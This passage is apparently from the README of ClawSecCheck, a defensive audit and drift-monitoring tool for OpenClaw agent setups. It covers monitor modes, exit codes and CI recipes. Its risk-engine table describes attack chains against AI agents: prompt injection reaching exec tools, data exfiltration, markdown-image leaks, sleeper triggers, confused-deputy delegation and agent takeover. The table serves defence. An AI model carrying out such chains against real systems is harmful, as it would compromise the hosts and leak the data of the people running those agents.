- **`--home` is not hermetic.** An absolute `agents.defaults.workspace` (or a per-agent
  `agents.list[].workspace` override) is followed even when it resolves OUTSIDE the `--home`
  directory you pointed ClawSecCheck at - by design (OpenClaw's own loader has no home-check, so
  rejecting it would be a false-negative skip, not a safety win). A test/staging `--home` can
  therefore still read your real workspace if the config says so. The same applies to a *derived*
  workspace built on `agents.defaults.workspace` - it inherits that path and escapes with it.
  Only the `workspace-<agent id>` form is confined to the state dir, because the id itself is
  canonicalised to a filesystem-safe form and cannot carry a path separator.
- **Which workspaces are scanned.** OpenClaw gives every configured agent its own workspace, and
  works out where it is by four rules: the agent's own `workspace`; for the default agent,
  `agents.defaults.workspace` or the plain `workspace` directory; otherwise
  `<agents.defaults.workspace>/<agent id>`; otherwise `workspace-<agent id>` under the state dir.
  ClawSecCheck follows all four, plus the three names OpenClaw's own documentation uses in its
  worked multi-agent example (`workspace`, `workspace-home`, `workspace-work`) so that a run
  which cannot read your config still scans something rather than nothing. Agent ids are
  canonicalised the way OpenClaw canonicalises them - lowercased, invalid characters collapsed
  to `-`, capped at 64 characters - so an agent called `Work Laptop` is looked for in
  `workspace-work-laptop`, which is where OpenClaw puts it. **The default agent is the one flagged `default`, or else the
  FIRST entry in `agents.list`** - so a config with a single agent has no derived workspace at
  all. One case is deliberately not covered: `OPENCLAW_PROFILE` moves the default agent's
  workspace to `workspace-<profile>`, and the environment an agent runs under cannot be read from
  a config file. If you use a profile, pass that workspace explicitly.
- **`--monitor` writes THREE files - use `--data-dir DIR` to isolate a run.** `--state` and
  `--events` alone do not: `--history` defaults independently to
  `~/.clawseccheck/history.jsonl`, so redirecting only the first two leaves a sandboxed or CI
  run appending a real-looking row to your live history. Each history row's `home` field names
  the audited path (as typed, sanitized - never an absolute path naming the operator), so a
  foreign row can be told apart by reading it, though nothing currently filters `--trend` by it.
  `--data-dir` moves the whole local store together - those three plus the coverage/freshness
  ledger `coverage.json`, which follows `--history`'s directory (the same place `--purge` looks
  for it), and the `report.pdf` a bare `--pdf` falls back to. The individual flags still work
  and still win when given explicitly.
- **A `--monitor` baseline is bound to the `--home` it was recorded for.** `--state` (or
  `--data-dir`) does not itself scope a baseline to one OpenClaw home - nothing stops two
  different homes from sharing one path. Pointing `--monitor` at the same `--state`/`--data-dir`
  with a *different* `--home` than the one the stored baseline describes is refused outright
  (`MONITORING NOT ESTABLISHED`, exit 1): nothing is compared and nothing is written (the score history included), so the real
  baseline is never silently rebased to the other home's values and the journal never fills with
  alerts about a machine that did not change. The identity check follows the resolved,
  symlink-and-`~`-expanded path, so the same home reached by two different spellings is never
  treated as a mismatch. A baseline saved before this check existed degrades to "unverified" on
  its first run afterward (disclosed, not silently trusted) rather than being blocked.
- **A first `--monitor` run needs an OpenClaw setup to take a baseline of.** When no baseline
  exists yet and `--home` holds no `openclaw.json` (or legacy `clawdbot.json`) - it is missing,
  empty, or simply the wrong directory, such as `~` instead of `~/.openclaw` - the run is
  refused (`MONITORING NOT ESTABLISHED`, exit 1, with or without `--exit-code`) and nothing is
  written, so a scheduled job pointed at the wrong place fails instead of staying green while
  watching nothing. Once a baseline exists, a config that later disappears is drift, not a
  refusal: it is journaled as a HIGH alert and the last known-good values are kept.
- Also worth knowing: `--state`/`--events`/`--history`'s containing directory is created `0700`
  (owner-only) the first time any of them is written (`safeio.secure_dir`) - a silent side effect
  outside the target file itself, with no message printed, from a tool that otherwise promises
  read-only.

**Is the watch still running?** `--brief` answers that in zero to five lines, and it is the one
mode safe to run unprompted at the start of a session:

```bash
clawseccheck --brief --exit-code
```

It reads the drift baseline, the event journal and the score history - and **writes nothing**.
No audit, no snapshot, no journal append. That is what makes it safe to run without asking.

**A healthy, recently-checked setup with nothing notable in the journal prints nothing at
all.** The old unconditional "Last drift check: Xh ago." restated recency with no signal and
every session paid its cost; it is gone. With `--exit-code`, the exit status carries the same
fact for a host agent that would rather check `rc != 0` than parse prose: 0 means silent and
healthy, non-zero means there is something to relay. A bare `--brief` (no `--exit-code`) always
returns 0 regardless of content, the same opt-in convention as `--monitor`'s own
`--exit-code`/`--fail-on`.

It exists because of two gaps nothing else covers. The cheapest attack on a scheduled monitor is
to **stop it running**: the attacker never touches `state.json` or the journal, so no file it
watches changes and no alert ever fires. And an alert is written to the journal **once** - if
nobody was reading at that moment, the signal effectively never existed, so `--brief` carries
serious events forward until you have seen them.

The staleness ladder, and where the numbers come from:

| Silence since the last check | What it says |
| --- | --- |
| under 3 days | nothing - healthy and quiet |
| 3-14 days | longer than this setup's usual gap - confirm the schedule is still in place |
| over 14 days | ClawSecCheck's own monitor has not run (a run with `--no-history`, or another tool, leaves no trace in its journal) |

Three days is not a guess. Measured on a real machine's history, the gap between consecutive
checks has a median near zero, a 90th percentile of 0.07 days and a **maximum of 1.90 days** - so
crossing three days means something stopped, not that checks are merely infrequent.

**What a fresh `--brief` does NOT prove.** It reports that a check ran recently and what the
journal holds. It says nothing about how much that check actually compared - a run can be recent
and still have skipped comparisons it could not make (see the scoping note above). "Checked an
hour ago" and "checked an hour ago and compared everything" are different claims, and only
`--monitor` itself makes the second one.

**Running it on a schedule.** If your agent is OpenClaw, ask it for the job rather than
writing one:

```bash
clawseccheck --cron-recipe
```

That prints **two** native OpenClaw cron jobs for your agent to create with its own `cron`
tool, and you want both. If your OpenClaw home or the store is not the default, pass
`--home` / `--data-dir` too: both are written, shell-quoted, into every command the recipe
prints (the poll, the two `Run:` lines and the `--brief` the backstop's message names), so
the schedule watches the setup you named (`--home` appears only when it is not
`~/.openclaw`).

1. **Tell me quickly.** Polls every five minutes using a `trigger.script` - OpenClaw's own
   mechanism for running a cheap headless check and waking the agent *only* when it returns
   `{ fire: true }`. The poll runs `--monitor --probe`, which reports drift without
   recording it, so the agent turn it wakes still sees the same drift and is the run that
   records it. Your alert latency becomes the poll interval instead of six hours, and no
   resident process is involved.
2. **The backstop.** The unconditional six-hourly job, unchanged.

**Why the second one is not optional.** OpenClaw treats a trigger script that errors or
times out as *do not fire*. So if the poll ever fails to run, job 1 goes **silent** - and a
security watch that goes quiet on error looks exactly like one with nothing to report. The
emitted script deliberately fires on anything it cannot determine, which covers the errors
it can see, but nothing inside a script can cover that script being killed or timing out.
The unconditional job is what covers it. The probe measures about 13 s against OpenClaw's
30 s trigger deadline: comfortable on an idle machine, not guaranteed on a loaded one.

The emitted script runs in an isolated QuickJS sandbox with no Node modules and no
`require`/`import`, so it reaches a shell only through OpenClaw's own tool catalogue, and
it reads the exit code out of the command's own output rather than out of a result field
this project has not pinned.

Both jobs print **only**: nothing
is written, no config is edited, and `openclaw cron` is never invoked, because installing a
recurring job as a side effect of being asked how to install one is not a decision this tool
gets to make. OpenClaw supplies the periodicity and the delivery to your phone; this tool
supplies neither and should not.

**A cron recipe for any other scheduler.** Pass `--exit-code` and read the exit status:
The threshold here is `--exit-code`'s default of HIGH and above. The job that
`--cron-recipe` prints sets `--fail-on medium` instead, because the arm that reports a
check leaving PASS emits at MEDIUM - at HIGH that whole class of regression returns 0.
Add `--fail-on medium` below if you want the shell variant to match.

> **`clawseccheck` here is shorthand for however you invoke this tool.** The console script
> exists only under a `pip`/`pipx` install; a ClawHub install puts a *directory* on disk and
> the entry point is `python3 <skill-dir>/audit.py`. Everything the tool prints - the "what
> you can do next" list and, most importantly, the job `--cron-recipe` emits - is written
> with the form you actually started it with, resolved at run time, so it is runnable as
> printed. If you are writing a script by hand, use whichever of the two works in your shell.

```bash
#!/bin/sh
clawseccheck --monitor --exit-code --data-dir ~/.clawseccheck
case $? in
  0) exit 0 ;;                         # nothing at or above the threshold
  3) echo "drift detected"; exit 1 ;;  # a HIGH-or-worse alert was recorded
  2) echo "bad usage"; exit 1 ;;       # argparse: a mistyped flag, not a finding
  *) echo "MONITORING NOT ESTABLISHED"; exit 1 ;;   # rc=1: the run could not record
esac
```

Three things about that:

- **`--exit-code` is off by default, and the default has not changed.** Severity stays advisory
  unless you ask for it, because a published recipe was built on `--monitor` always returning 0
  and upgrading should not break anyone running it under `set -e`.
- **`rc=1` is reserved** for "monitoring is not established" - the run could not write its state
  or journal, so nothing was recorded and the next run will not know this one happened. Drift
  therefore exits **3**, so a cron job can tell "something changed" from "the check is not
  actually running". Collapsing both onto one code would lose the more important of the two.
  **`rc=3`, not 2, because argparse exits 2 on any usage error** - a mistyped flag would
  otherwise read as a finding.
- **`rc=3` means the alerts were recorded**, not merely computed. A run that deliberately skips
  persistence (an unseeded live-test verdict) exits 0 even with alerts on screen, because the
  next run will report them again.
- **The threshold is HIGH and above**, and `--fail-on SEVERITY` moves it. HIGH+ covers every alert
  that asserts a security regression while leaving out the INFO advisories, which are the ones
  that would page you at 3am for a counter going up. **INFO alerts cannot be selected at any
  threshold** - the ranking runs critical/high/medium/low only - so treat the exit code as a
  gate on regressions, not as a complete summary of the run.

**A machine channel for JSON consumers.** `--monitor --json` prints a payload instead of the
human report (`--exit-code`/`--fail-on` above still gate the exit status the same way; this is
the same run, a second way to read its result):

```bash
clawseccheck --monitor --json --data-dir ~/.clawseccheck
```

```json
{
  "alerts": [{"severity": "HIGH", "message": "..."}],
  "notes": [{"category": "config_blind", "message": "..."}],
  "baseline_status": "ok",
  "persisted": true,
  "fully_compared": false,
  "score": null,
  "grade": null,
  "graded": false,
  "baseline_reference": "4f660e3f33cf4d13ec634e1859c07e885698a50eac372820e92fbf39cb7ae896"
}
```

- **`alerts`** - exactly what `diff()` reports for this run; each entry is a `(severity,
  message)` pair, unchanged by this channel existing.
- **`notes`** - the comparisons this run declined to make (a blind config, a truncated
  collection, a baseline written by an older build, and so on - see the scoping note above). A
  note is never an alert: it never appears in `alerts`, and it never reaches `events.jsonl`.
- **`baseline_status`** - `"absent"` (first run), `"corrupt"` (a prior baseline existed and could
  not be used), or `"ok"`.
- **`persisted`** - whether this run's state/journal writes actually landed. See "Do NOT script
  around the exit code" above `rc=1`/`rc=3` for what happens when they did not.
- **`fully_compared`** - **true only when there was a usable prior baseline
  (`baseline_status == "ok"`) AND `notes` is empty.** Neither half alone is enough: `notes` is
  empty on a first run too (there being nothing yet to compare against is not the same as having
  compared everything), and a valid prior baseline can still coexist with skipped comparisons.
  A first run is therefore correctly reported `fully_compared: false` - that is expected, not a
  fault to fix.
- **What `fully_compared` will actually be, today: `false`.** Measured on a healthy pair -
  unchanged home, zero alerts, `baseline_status: "ok"` - it still came back `false`, because a
  bare `--monitor` run does not earn a grade (see `graded`, and E-077's five-layer rule), so the
  score comparison emits a note on every run that has a prior baseline. Two further notes are
  routine on a real machine (host security tools not confirmed for the previous run, and too
  little recorded activity to judge behaviour). So read `fully_compared` as the strict
  definition above and **not** as a health indicator: it is a claim about coverage, and this
  mode's coverage is genuinely partial by construction. To learn whether a given run skipped
  more than it usually does, compare the `category` values in `notes` between runs rather than
  waiting for this flag to flip.
- **`fully_compared` carries no exit-code weight**, deliberately. `--exit-code`/`--fail-on`
  remain exactly the function of `alerts`/`persisted` described above; a partial run with no
  alerts still exits 0, and a complete run with a HIGH+ alert still exits 3. A published cron
  recipe depends on that not changing, and a second exit-code axis was rejected for the same
  reason a second `--exit-code`-shaped flag was: read `fully_compared`/`notes` from the JSON if
  the scope of a clean run matters to your automation.

`--data-dir DIR` is worth using in any scripted context. `--monitor` writes three files, and
before this the score history defaulted independently of the other two - so redirecting
`--state` and `--events` for a scratch run quietly kept appending to your real history.
`--data-dir` moves the whole local store together - those three plus the coverage/freshness
ledger, which follows `--history`'s directory, and the `report.pdf` a bare `--pdf` falls back to.
An explicitly given `--state`/`--events`/`--history` still wins.

Without `--exit-code`, the older gate off the journal still works:

```bash
#!/bin/sh
# rc=1 only when a NEW CRITICAL event was journaled since the last time this ran.
EVENTS=~/.clawseccheck/events.jsonl
MARK=~/.clawseccheck/.cron-last-count
clawseccheck --monitor >/dev/null 2>&1
prev=$(cat "$MARK" 2>/dev/null || echo 0)
curr=$(wc -l < "$EVENTS" 2>/dev/null || echo 0)
echo "$curr" > "$MARK"
[ "$curr" -gt "$prev" ] || exit 0
tail -n "+$((prev + 1))" "$EVENTS" | grep -q '"level": "CRITICAL"' && exit 1
exit 0
```

## Highest-risk paths

Beyond individual checks, ClawSecCheck runs a **risk engine** that looks for dangerous
*combinations* - capability chains where two or more co-occurring properties make a
compromise catastrophic or trivial to execute.

The highest-risk chains it detects now span **RISK-01..RISK-26**:

| ID | Severity | Chain |
|----|----------|-------|
| RISK-01 | CRITICAL | Untrusted sender (open DM/group) -> exec/write/elevated tool -> host/filesystem |
| RISK-02 | HIGH | Untrusted input -> sensitive data reachable -> outbound/exec (Lethal Trifecta) |
| RISK-03 | HIGH | Untrusted ingress + no execution sandbox -> exec/write directly on host |
| RISK-04 | HIGH | Mutable agent identity (name-matching) -> elevated/exec tools -> privilege escalation |
| RISK-05 | HIGH | Browser SSRF to private network -> secrets/credentials -> exfiltration |
| RISK-06 | CRITICAL | Open/untrusted surface -> control-plane endpoint -> full agent takeover |
| RISK-07 | HIGH | Exec/write tool (no approval gate) -> writable bootstrap/identity files -> persistent compromise |
| RISK-08 | MEDIUM | Multi-user channel -> shared session (`dmScope="main"`) -> cross-user data leak |
| RISK-09 | CRITICAL | Malicious installed skill -> reachable secrets/data -> outbound egress -> exfiltration |
| RISK-10 | MEDIUM | Untrusted input -> agent can exec/write on host -> no host detection (IDS/audit/FIM/EDR) -> a breach would be invisible |
| RISK-11 | HIGH | Cross-agent trifecta reassembly (confused deputy): untrusted-input agent -> drives a sensitive-data agent -> drives an outbound agent across non-wall delegation edges |
| RISK-12 | HIGH | Untrusted input + broad/unscoped write capability -> filesystem tamper/persistence |
| RISK-13 | HIGH | Markdown-image exfil + writable memory/bootstrap = persistence / exfil |
| RISK-14 | HIGH | Wildcard-elevated sender + heartbeat -> self-escalating autonomy loop |
| RISK-15 | HIGH | Untrusted context + browser SSRF to private network -> metadata/credential exfiltration |
| RISK-16 | HIGH | RW workspace + host bind + plaintext gateway credential path -> control-plane takeover |
| RISK-17 | HIGH | Conditional sleeper trigger + scheduled execution = delayed RCE |
| RISK-18 | HIGH | Untrusted context + cron + heartbeat = persistent autonomous foothold |
| RISK-19 | MEDIUM | Audit/security-themed skill co-installed with an exec/network/write skill -> its "looks clean" summary is borrowed as an approval signal for the high-capability one |
| RISK-20 | HIGH | Gateway reachable beyond loopback + `hooks.enabled` + an unconstrained hook session-key / agent-routing policy -> a hook-token holder writes into sessions and agents it was never meant to reach |
| RISK-21 | MEDIUM | Open group channel + a trajectory-logged group-origin session that provably invoked a high-blast tool -> an untrusted surface has demonstrably reached a dangerous primitive |
| RISK-22 | MEDIUM | A single MCP server's own tool set spans untrusted-input + sensitive-read + egress roles -> co-resident toxic flow, even when every individual tool is safe in isolation |
| RISK-23 | HIGH | 2+ independent persistence anchors (Python auto-exec, systemd unit, per-turn skill hook, covert tunnel) fired at once -> an eviction-resistant foothold |
| RISK-24 | MEDIUM | Confirmed default-deny egress policy + an ENROLLED tunnel/mesh-VPN transport on the host (not just a `which()`-found binary) + agent can act on untrusted input -> destination-based egress filtering is defeated for traffic riding that transport |
| RISK-25 | MEDIUM | Non-canonical marketplace feed + install-policy gate disabled (or its exec path-safety bypassed) -> skills and plugins install from a non-default source with nothing reviewing what arrives |
| RISK-26 | HIGH | Skill Workshop autonomous authoring enabled + an untrusted-ingress leg (open DM/group policy, or hooks with an unconstrained session-key) -> one inbound message becomes persistent executable code on disk |

**A known limit of RISK-03.** RISK-03 treats only sandbox mode `off` or absent as "no
sandbox". Mode `non-main` leaves the agent's own main session unsandboxed, and check B4
reports that as a WARN, but it does **not** open RISK-03, so a setup can show the B4 WARN
without a RISK-03 chain (RISK-01 and RISK-12 may still fire for the same setup). This is
deliberate. A per-peer `session.dmScope` (`per-peer`, `per-channel-peer`,
`per-account-channel-peer`) gives each channel DM its own session, and `non-main` does
sandbox those. Treating `non-main` as "no sandbox" in RISK-03 raised a false chain on
clean configurations that use exactly that shape, so the two are left unaligned rather
than guessed at. With `session.dmScope` set to `main`, DMs do land in the main session,
so there the missing chain is a real gap. Treat the B4 WARN as the signal for `non-main`,
and set the mode to `all` if the main session must be contained.

Each chain fires **only when every link has positive evidence** - no chain is invented from
absent or UNKNOWN data, so findings are evidence-gated, which keeps false positives low -
but this is a heuristic audit, not a guarantee; manual review is still required. The risk
engine does not change the deterministic A-F score; it surfaces separately so you can see
the worst-case paths at a glance without score inflation.

```bash
python3 audit.py --risk-paths       # print the highest-risk chains section only
python3 audit.py --json             # includes a "risk_paths" array in the JSON envelope
```

The `--risk-paths` output is also appended to the default report when any chain fires.

## CI / automation

```bash
python3 audit.py --sarif results.sarif --fail-on high   # write the SARIF **and** fail the job
python3 audit.py --sarif results.sarif      # write SARIF 2.1.0 locally (for GitHub Code Scanning upload step)
python3 audit.py --fail-on high             # exit 1 if any unsuppressed FAIL at or above HIGH exists
python3 audit.py --exit-code                # exit 1 on any FAIL verdict (six sources - see below)
```

The SARIF file is written to the path you choose - ClawSecCheck never uploads it anywhere.
`--fail-on` and `--exit-code` do not change the default exit code (0) when omitted, preserving
backward compatibility.

**One output file per run.** Without `--dashboard`, passing two of `--badge`, `--html`,
`--sarif`, `--pdf` writes only one of them: the earlier one in that list wins, and stderr
names the other (`note: --sarif ignored (running --html)`). So `--sarif results.sarif --html
report.html` writes the HTML and leaves no `results.sarif` for an upload step to find; give
each artifact its own run. `--save` with `--html` behaves the same way (the HTML is written,
`note: --save has no effect with --html`). With `--dashboard`, `--sarif` and `--html` together
wrote both files. The order is also listed in [references/cli-flags.md](../references/cli-flags.md)
under "Mode precedence".

**Which modes the gate reaches.** `--fail-on`/`--exit-code` work on the default report path
(including with `--json` or `--save`) and on every mode that renders that audit as an
artifact: **`--sarif`, `--html`, `--badge`, `--pdf`, `--dashboard`** (with or without
`--full`). The gate never aborts the run - the artifact is still written on the run that
exits 1, because uploading it is usually the step after the one that fails. `--monitor` has
the gate on its own terms (it ranks drift *alerts*, not findings, and defaults to HIGH).

The derived-view modes - `--next`, `--sbom`, `--risk-paths`, `--incident`, `--incident-open`,
`--judge-packet`, `--dashboard-findings`, `--show-suppressed`, `--trend`, `--percentile` - do
**not** gate, and
say so on stderr when you pass one of the flags. The `--vet` family has a separate exit-code
contract of its own (1 on `CAUTION` or `DO-NOT-INSTALL`, 2 on a target that is not there),
described in its own section.

Note that `rc 1` from an artifact mode has two possible causes: the gate tripped, or the
file could not be written. A failed write always exits non-zero and prints the reason, so a
non-zero exit can never be read as "the artifact is there and clean".

**Telling a real FAIL apart from a run that could not complete
(`--exit-code-scheme graduated`).** By default (`--exit-code-scheme binary` - unchanged from
every release before this flag existed), a genuine severity-tripping FAIL and a run that
never produced a trustworthy verdict at all - a tool crash, a scan cut short by its own time
budget, or an unreadable/absent config - are the same exit code
(1). A CI job reading only `$?` cannot tell "your setup has a real problem" apart from "the
tool itself did not finish". `--exit-code-scheme graduated` reuses `--monitor`'s own 0/1/3
convention instead of inventing a second one. This flag, like `--fail-on`/`--exit-code`
themselves, has **no effect** on `--vet`/`--vet-skill`/`--vet-plugin`/`--vet-mcp`/`--advise`
(a note on stderr says so): vet keeps its own separate contract, described below:

- **0** - clean; the gate did not trip.
- **1** - could not produce a trustworthy verdict: a crash, `ScanBudgetExceeded`,
  an unreadable/absent config, or (under `--full`) a layer that was actually
  attempted and errored out.
- **3** - a real, severity-tripping FAIL at the `--fail-on`/`--exit-code` gate.
- **2 is never returned by this logic** - argparse itself owns exit code 2 for a usage error
  (a mistyped flag), the identical reservation `--monitor`'s own 0/1/3 scheme already makes.
- **2** is also what an empty output path gets (`--save ""`, like `--html ""`, `--sarif ""`,
  `--badge ""` and `--pdf ""`): a usage message on stderr and nothing written.
- **141** - the reader of stdout closed the pipe early (`clawseccheck --json | head -c 0`), the
  shell convention 128 + SIGPIPE. Nothing is printed about it: that is normal use, not an error.
  When the pipe closed only after the run had finished computing, the run's own exit code is
  returned instead, so `--exit-code` still reports its verdict.

Under `--json`, stdout is exactly one JSON document. The human lines that follow a run -
`(run saved as ...)`, `(report saved to ...)` - go to stderr instead of trailing the document
(without `--json` they stay on stdout). `--sbom` always prints a document, so its
`(SBOM run saved as ...)` line is always on stderr. If the OpenClaw home cannot be
read, `--json` prints `{"error": ..., "tool": "clawseccheck", "version": ...}` on stdout and the
same sentence on stderr; the exit code is `1` as before. `--json` has no effect with `--badge`,
`--html`, `--sarif` or `--pdf` (a note on stderr says so): those modes print their own
confirmation line, not a JSON document.

```bash
clawseccheck --fail-on high --exit-code-scheme graduated
case $? in
  0) exit 0 ;;                                        # clean
  3) echo "real FAIL at HIGH or above"; exit 1 ;;
  2) echo "bad usage"; exit 1 ;;                       # argparse: a mistyped flag
  *) echo "could not produce a verdict - see stderr"; exit 1 ;;
esac
```

Purely additive and opt-in: omitting `--exit-code-scheme`, or passing
`--exit-code-scheme binary` explicitly, changes nothing about an existing `--fail-on`/
`--exit-code` invocation - every case in the "What `--exit-code` actually trips on" list
below still exits exactly `1` under the default scheme. `--exit-code-scheme` has no effect
on a run that passes neither `--fail-on` nor `--exit-code` (the exit code stays whatever that
run already returns), and no effect on `--monitor`, which has always had its own graduated
0/1/3 contract.

**`--fail-on SEVERITY` (`critical` / `high` / `medium` / `low`).** Exits 1 when any
**unsuppressed FAIL finding at or above SEVERITY** exists - inclusive, so `--fail-on high`
also trips on a `critical`. "Unsuppressed" is the identical rule `--exit-code` already uses:
an ordinary suppressed finding does not trip it, but a suppressed `critical`/`high` FAIL (or
a sensitive check id) still does - one `.clawseccheckignore` line can't silently turn a CI
gate green. This is a **findings-only** gate; it never reads the score, so it needs no live
agent - the reason it exists: under the layered product model a bare CI run has no live
agent to grade, and `--fail-on` (like `--exit-code`) never needed one.

**Migrating from `--fail-under`:** it was removed - a default run no longer carries a score
(a grade now requires all five layers to have run), so a score-based gate had nothing honest
to threshold. Use `--fail-on <severity>` instead (`critical` is the closest like-for-like
replacement for a strict `--fail-under` gate), or `--exit-code` to trip on any FAIL regardless
of severity.

**Per-severity counters, for asserting on numbers without a grade.** `--json` carries
`fail_counts_by_severity` (`{"critical": N, "high": N, "medium": N, "low": N}`) and `--sarif`
carries the same counts at `runs[0].properties.analysisCompleteness.failCountsBySeverity` -
both counting the identical unsuppressed-FAIL set `--fail-on` gates on, so a CI script can
assert `fail_counts_by_severity.critical == 0` directly instead of parsing prose.

**What `--exit-code` actually trips on.** Not only audit findings - most of the six
sources are not findings at all, so nothing else in the report announces them:

1. any **unsuppressed `FAIL` audit finding**;
2. under `--full`, a **`FAIL` MCP server** from the appended vet-mcp section;
3. under `--full`, a **`DANGEROUS` (`FAIL`) installed skill** from the appended skill
   sweep;
4. under `--full` (and not `--fast`), a **`DANGEROUS` (`FAIL`) installed plugin** from
   the pipeline's plugin sweep (F-150);
5. on **any** run, a present-but-**unparseable** `openclaw.json` - a broken config yields
   only `UNKNOWN`/`WARN` findings, so a FAIL-only gate would otherwise stay green on it;
6. on **any** run, a **wholly absent** `openclaw.json` (no config found at all, B-363) -
   strictly less information than a present-but-unparseable one, so it trips the gate the
   same way source 5 does rather than falling through to a misleading green.

Sources 2-4 are **FAIL-only**, exactly like source 1: a `SUSPICIOUS` (WARN) server,
skill, or plugin does not redden the gate. Neither does an **incomplete sweep** - a
target that was skipped or only partially scanned is reported as such in the printed
section and excluded from the "safe" tally, but it never moves the exit code. "We did
not look at everything" is disclosed in the section, not by failing your pipeline. The
adjudication phase (the judge packet, and any `--judged-bundle` "second opinion") never
trips this either - it is advisory-only by design, same as everywhere else in this tool.

Note that `--vet`'s exit code is a **separate** contract: it returns 1 on a
`CAUTION`/`DO-NOT-INSTALL` verdict (see `--vet TARGET` below), where a WARN *does* count.

**`2` means the target could not be assessed at all** - the reason goes to stderr, stdout
stays empty, no dossier is rendered and the word `CAUTION` is never spent on it. It is a
usage error, not a verdict: the same code an empty target (`--vet ""`) already returned,
and argparse's own. So a pipeline can branch three ways - `0` clean, `1` something to act
on, `2` fix the command line - where before a mistyped target was indistinguishable from a
risky one.

- `--vet`, `--vet-skill`, `--vet-plugin`, `--advise` return it when the **path** you named
  is not there, is a symlink to something that is not there, or cannot be reached (a parent
  directory that cannot be read). A directory that is there but cannot be listed is not
  this case: it gets a `CAUTION` dossier and exits `1`. `--advise`
  is the surface whose whole job is the install decision, so rendering one about a subject
  that was never examined - which it used to do, at `0` - was the worst instance of this.
- `--vet-mcp` returns it when the **name** you gave is not a configured MCP server and is
  not a readable spec file either. This one used to exit `0` - the code a clean vet
  returns - so a typo was reported as "checked it, nothing to act on".
- `--vet` and `--advise` also return it when your `openclaw.json` itself could not be read
  and the target is not a path. The message says so rather than reporting only the missing
  path: whether the name is a configured MCP server was never established, and "no such
  file" alone would state one fact and imply another.

A target that **exists** but yields nothing analysable is a different case and keeps its
dossier: there really is something there, and "I looked and could not tell" is an honest
UNKNOWN. The dossier words it `CAUTION`, and it exits `1` like every other `CAUTION` (it
exited `0` before). So an unparseable spec file, an empty directory, a self-referencing
symlink and a configured server the vet cannot judge are all `CAUTION`, exit `1`.
`--vet-mcp NAME` with an `openclaw.json` that is missing or unreadable cannot tell a typo
from a configured server, so it is the same `CAUTION`, exit `1`, not `2`. `--vet-mcp` with no
value at all is its "every configured server" form and follows the same rule: `CAUTION`
(a server the vet cannot judge, or an `openclaw.json` that is missing or cannot be read)
exits `1` - it exited `0` before - and a readable config with no MCP servers is `N/A`,
exit `0`.

`--vet-source` judges an identity - a slug, a URL, a package spec - with no filesystem or
config lookup behind it, so there is no "not found" state for `2` to describe and it never
returns it.

### Vet verdicts and exit codes

The exit code follows the verdict word the dossier prints, never the finding list, and the
modes agree for the same target.

| Mode | `INSTALL` | `CAUTION` | `DO-NOT-INSTALL` | target not there |
| --- | --- | --- | --- | --- |
| `--vet`, `--vet-skill`, `--vet-plugin`, `--vet-mcp [NAME]`, `--advise` | `0` | `1` | `1` | `2` |
| `--vet-source` (identity only) | not used | `0` when there is no known-bad record, `1` for a suspicious shape | `1` | never `2` |

Nothing that prints `CAUTION` exits `0` in the first row, so `--vet ... || fail` is a safe
install gate. `--vet-source` is a reputation gate on an identity, not an inspection: "no
known-bad record" is a `CAUTION` by design (it cannot prove unseen code safe) that exits `0`
so a pipeline can go on to fetch the source and run `--vet` on it.

### Pipeline recipes

Three complete, copy-pasteable configs - each installs ClawSecCheck, runs it against the
home the runner checks out (or the default `~/.openclaw` if your pipeline provisions one),
gates on `--fail-on high`, and archives the report even on the run that fails, because the
report is usually what the next step (a Code Scanning upload, a build artifact, a human
review) needs. Pin the install to a released tag (`@vX.Y.Z`) rather than tracking `main`, the
same recommendation `pipx install` already carries elsewhere in this file.

**GitHub Actions** (`.github/workflows/clawseccheck.yml`) - SARIF uploads straight into
GitHub Code Scanning, so findings show up as annotations on the PR diff:

```yaml
name: ClawSecCheck
on: [push, pull_request]

jobs:
  audit:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      security-events: write   # required by upload-sarif
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with:
          python-version: "3.11"
      - name: Install ClawSecCheck
        run: pipx install "git+https://github.com/gl0di/clawseccheck@vX.Y.Z"
      - name: Audit and write SARIF
        id: audit
        run: clawseccheck --sarif results.sarif --fail-on high
        continue-on-error: true   # the gate must not skip the upload step below
      - name: Upload SARIF to GitHub Code Scanning
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: results.sarif
      - name: Fail the job if the audit gate tripped
        if: steps.audit.outcome == 'failure'
        run: exit 1
```

**GitLab CI** (`.gitlab-ci.yml`) - GitLab has no native SARIF viewer and no generic-report
mapping for this tool's JSON shape, so this recipe uses `--json` and attaches the result as
a plain artifact rather than claiming an integration GitLab does not have:

```yaml
clawseccheck:
  stage: test
  image: python:3.11-slim
  before_script:
    - pip install --quiet pipx
    - pipx install "git+https://github.com/gl0di/clawseccheck@vX.Y.Z"
    - export PATH="$PATH:/root/.local/bin"
  script:
    - clawseccheck --json --save results.json --fail-on high
  artifacts:
    when: always   # keep the report even on the run that fails the gate
    paths:
      - results.json
```

Download `results.json` from the pipeline's artifact browser, or add a later job step that
parses `fail_counts_by_severity` out of it for a custom summary (see below).

**Jenkins** (declarative `Jenkinsfile`) - a `sh` step already fails the stage on a non-zero
exit with no extra plumbing, unlike the two CI systems above:

```groovy
pipeline {
    agent any
    stages {
        stage('ClawSecCheck') {
            steps {
                sh 'pipx install "git+https://github.com/gl0di/clawseccheck@vX.Y.Z"'
                sh 'clawseccheck --sarif results.sarif --fail-on high'
            }
        }
    }
    post {
        always {
            // Runs whether or not the sh step above failed the build, so the report
            // from a failing run is archived exactly like a passing one.
            archiveArtifacts artifacts: 'results.sarif', allowEmptyArchive: true
        }
    }
}
```

**The severity threshold IS the CI allowlist - no extra code or config needed.**
`--fail-on <severity>` already does what a separate allowlist mechanism would: set it to
`medium` to let LOW findings through indefinitely while still failing on MEDIUM and above,
or to `critical` to gate on nothing less than the top tier. There is no separate list to
maintain and no risk of it drifting from what the report actually shows, because both read
the identical unsuppressed-FAIL set. For a gate finer than one threshold - say, "fail
immediately on any HIGH or CRITICAL, but only fail on MEDIUM findings once there are 3 or
more" - add one small step after the audit that reads the counts already computed for you:
`--json`'s `fail_counts_by_severity` (`{"critical": N, "high": N, "medium": N, "low": N}`)
or SARIF's identical `runs[0].properties.analysisCompleteness.failCountsBySeverity`. Both
are populated from the exact set `--fail-on` gates on, so a script reading them agrees with
the command line by construction rather than by two people keeping two numbers in sync.

## More tools

**Quick CLI reference** (every flag is local - no network - and none of them
change your OpenClaw config; some write their own local output files when you
ask, noted below):

**Nothing was removed.** The three modes are how the tool is *presented*; every flag below still
exists and still works, and the CI/power surface is unchanged. The grouping just matches
`--functions`, so the deep list and the front door tell one story.

